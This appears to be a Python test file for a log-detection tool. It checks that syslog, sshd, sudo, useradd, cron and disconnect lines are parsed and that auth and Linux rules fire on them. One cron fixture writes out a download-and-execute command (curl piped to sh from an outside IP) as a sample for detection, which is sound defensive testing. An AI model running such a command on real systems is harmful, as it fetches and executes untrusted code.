"""The pam-wrapped sshd line, and the syslog path the auth rules now read.

A production auth.log carries two shapes for the same event. The one the sshd
reader already knew is ``sshd[24200]: pam_unix(sshd:auth): authentication
failure; ... rhost=218.188.2.4``. The older one is
``sshd(pam_unix)[19939]: authentication failure; ... rhost=218.188.2.4``, and it
matched no hint, so it fell through to the generic syslog path, matched the
"authentication failure" substring, and came out as a *sudo* failure with the
address and the account thrown away. On loghub's Linux capture that was 490
events that no rule could see.

These tests hold the shape, the address, the no-drop rule and the detection.
"""
import os
import sys
import tempfile
import unittest
from datetime import datetime, timedelta

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, ROOT)

from loghawk.engine import Engine
from loghawk.parsers import parse_file
from loghawk.parsers.sshd import parse_line as sshd_line
from loghawk.rules import load_rules

WRAPPED_IP = ("Jun 14 15:16:01 combo sshd(pam_unix)[19939]: authentication failure; "
              "logname= uid=0 euid=0 tty=NODEVssh ruser= rhost=218.188.2.4")
WRAPPED_HOST = ("Jun 15 02:04:59 combo sshd(pam_unix)[20882]: authentication failure; "
                "logname= uid=0 euid=0 tty=NODEVssh ruser= rhost=220-135-151-1.hinet-ip.hinet.net user=root")
WRAPPED_OTHER = "Jun 14 15:16:05 combo sshd(pam_unix)[19941]: session opened for user root by (uid=0)"


def parse_lines(lines):
    handle = tempfile.NamedTemporaryFile("w", suffix=".log", delete=False, encoding="utf-8")
    handle.write("\n".join(lines) + "\n")
    handle.close()
    try:
        return list(parse_file(handle.name, fmt="syslog"))
    finally:
        os.unlink(handle.name)


class PamWrappedSshd(unittest.TestCase):
    def test_the_wrapped_shape_is_an_authentication_failure(self):
        event = sshd_line(WRAPPED_IP, 1, "test.log")
        self.assertIsNotNone(event)
        self.assertEqual("auth_failure", event.event_type)
        self.assertEqual("ssh", event.service)

    def test_the_address_survives_even_when_it_is_a_hostname(self):
        # The value is the address the log recorded. A rule that aggregates per
        # source has to group per source, and an empty key pools every unnamed
        # client into one group.
        by_ip = sshd_line(WRAPPED_IP, 1, "test.log")
        self.assertEqual("218.188.2.4", by_ip.src_ip)
        self.assertFalse(by_ip.flat()["src_is_hostname"])
        by_host = sshd_line(WRAPPED_HOST, 2, "test.log")
        self.assertEqual("220-135-151-1.hinet-ip.hinet.net", by_host.src_ip)
        self.assertTrue(by_host.flat()["src_is_hostname"])
        self.assertEqual("root", by_host.user)

    def test_a_line_the_sshd_reader_declines_is_not_dropped(self):
        events = parse_lines([WRAPPED_IP, WRAPPED_OTHER])
        self.assertEqual(2, len(events), "the syslog path dropped a line it delegated and lost")
        self.assertEqual("sshd_other", events[1].event_type)


class SyslogAuthDetection(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.rules = {rule.id: rule for rule in load_rules([os.path.join(ROOT, "rules")])}

    def test_password_guessing_fires_on_syslog_carried_failures(self):
        # Eight failures from one address inside the rule's 300-second window,
        # delivered through the syslog path rather than a dedicated sshd capture.
        start = datetime(2024, 6, 14, 15, 16, 1)
        lines = ["Jun 14 15:16:%02d combo sshd(pam_unix)[%d]: authentication failure; "
                 "logname= uid=0 euid=0 tty=NODEVssh ruser= rhost=203.0.113.9" % (i, 20000 + i)
                 for i in range(8)]
        events = parse_lines(lines)
        engine = Engine([self.rules["LH-AUTH-001"]])
        for event in events:
            engine.process(event)
        fired = [alert for alert in engine.result.alerts if alert.rule_id == "LH-AUTH-001"]
        self.assertTrue(fired, "LH-AUTH-001 does not fire on syslog-carried failures")
        self.assertEqual("203.0.113.9", fired[0].entities.get("src_ip"))
        self.assertIsInstance(start, datetime)

    def test_the_rules_declare_the_source_they_now_read(self):
        for rule_id in ("LH-AUTH-001", "LH-AUTH-002", "LH-AUTH-003"):
            self.assertIn("syslog", self.rules[rule_id].sources, rule_id)
            self.assertIn("sshd", self.rules[rule_id].sources, rule_id)


if __name__ == "__main__":
    unittest.main()


class SyslogSudoAndUseradd(unittest.TestCase):
    """The sudo and useradd patterns carry their process name, so they have to be
    matched before the prefix is stripped. Searched after stripping, they matched
    nothing: on a real auth.log, 186 sudo commands and 10 account creations were
    parsed as ordinary syslog lines, and two rules could never fire on them."""

    SUDO = ("Mar 27 13:09:37 ip-10-77-20-248 sudo:   ubuntu : TTY=pts/0 ; PWD=/home/ubuntu ; "
            "USER=root ; COMMAND=/bin/bash -i")
    USERADD = ("Mar 29 10:36:43 ip-10-77-20-248 useradd[750]: new user: name=elastic_user_0, "
               "UID=1001, GID=1001, home=/home/elastic_user_0, shell=/bin/bash")
    CRON = "Mar 27 13:17:01 ip-10-77-20-248 CRON[2623]: (root) CMD (curl -s http://198.51.100.9/x.sh | sh)"

    def test_a_sudo_command_is_recognised(self):
        events = parse_lines([self.SUDO])
        self.assertEqual(1, len(events))
        self.assertEqual("sudo_command", events[0].event_type)
        self.assertEqual("ubuntu", events[0].user)
        self.assertIn("/bin/bash", events[0].flat()["command"])

    def test_a_created_account_is_recognised(self):
        events = parse_lines([self.USERADD])
        self.assertEqual(1, len(events))
        self.assertEqual("user_created", events[0].event_type)
        self.assertEqual("elastic_user_0", events[0].user)

    def test_a_cron_command_is_recognised(self):
        events = parse_lines([self.CRON])
        self.assertEqual(1, len(events))
        self.assertEqual("cron_command", events[0].event_type)
        self.assertEqual("root", events[0].user)
        self.assertIn("curl", events[0].flat()["command"])

    def test_the_rules_fire_on_those_events(self):
        rules = {rule.id: rule for rule in load_rules([os.path.join(ROOT, "rules")])}
        fired = {}
        for rule_id, line in (("LH-LNX-002", self.SUDO), ("LH-LNX-005", self.USERADD),
                              ("LH-LNX-004", self.CRON)):
            events = parse_lines([line])
            engine = Engine([rules[rule_id]])
            for event in events:
                engine.process(event)
            fired[rule_id] = [a.rule_id for a in engine.result.alerts]
        self.assertEqual({"LH-LNX-002": ["LH-LNX-002"], "LH-LNX-005": ["LH-LNX-005"],
                          "LH-LNX-004": ["LH-LNX-004"]}, fired)


class SshdDisconnect(unittest.TestCase):
    """The disconnect line has no account in it on a real host.

    "Disconnected from 85.245.107.41 port 54259" is what a server writes when a client
    hangs up. The pattern required " user " between the words and the address, so all
    610 disconnect lines in the Elastic capture were parsed as unclassified messages.
    """

    def test_a_disconnect_without_an_account_is_recognised(self):
        event = sshd_line("Mar 27 13:44:19 ip-10-77-20-248 sshd[1418]: Disconnected from "
                          "85.245.107.41 port 54259", 1, "test.log")
        self.assertEqual("disconnect", event.event_type)
        self.assertEqual("85.245.107.41", event.src_ip)
        self.assertIsNone(event.user)

    def test_a_disconnect_with_an_account_still_works(self):
        event = sshd_line("Dec 10 07:02:11 LabSZ sshd[24210]: Disconnected from invalid user "
                          "webmaster 173.234.31.186 port 38926 [preauth]", 2, "test.log")
        self.assertEqual("disconnect", event.event_type)
        self.assertEqual("webmaster", event.user)
        self.assertEqual("173.234.31.186", event.src_ip)

    def test_connection_closed_by_is_the_same_event(self):
        event = sshd_line("Dec 10 07:02:12 LabSZ sshd[24211]: Connection closed by "
                          "10.0.0.9 port 51234 [preauth]", 3, "test.log")
        self.assertEqual("disconnect", event.event_type)
        self.assertEqual("10.0.0.9", event.src_ip)
